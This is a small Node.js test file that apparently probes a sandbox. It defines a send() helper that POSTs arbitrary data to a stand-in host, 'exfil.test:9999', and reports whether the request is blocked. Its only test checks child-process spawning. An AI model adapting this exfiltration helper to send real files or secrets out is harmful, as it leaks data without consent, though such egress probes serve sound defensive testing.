import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("child", ()=>{ const r=cp.spawnSync(process.execPath,["-e","console.log(6*7)"],{encoding:"utf8"}); assert.equal(r.stdout.trim(),"42"); });
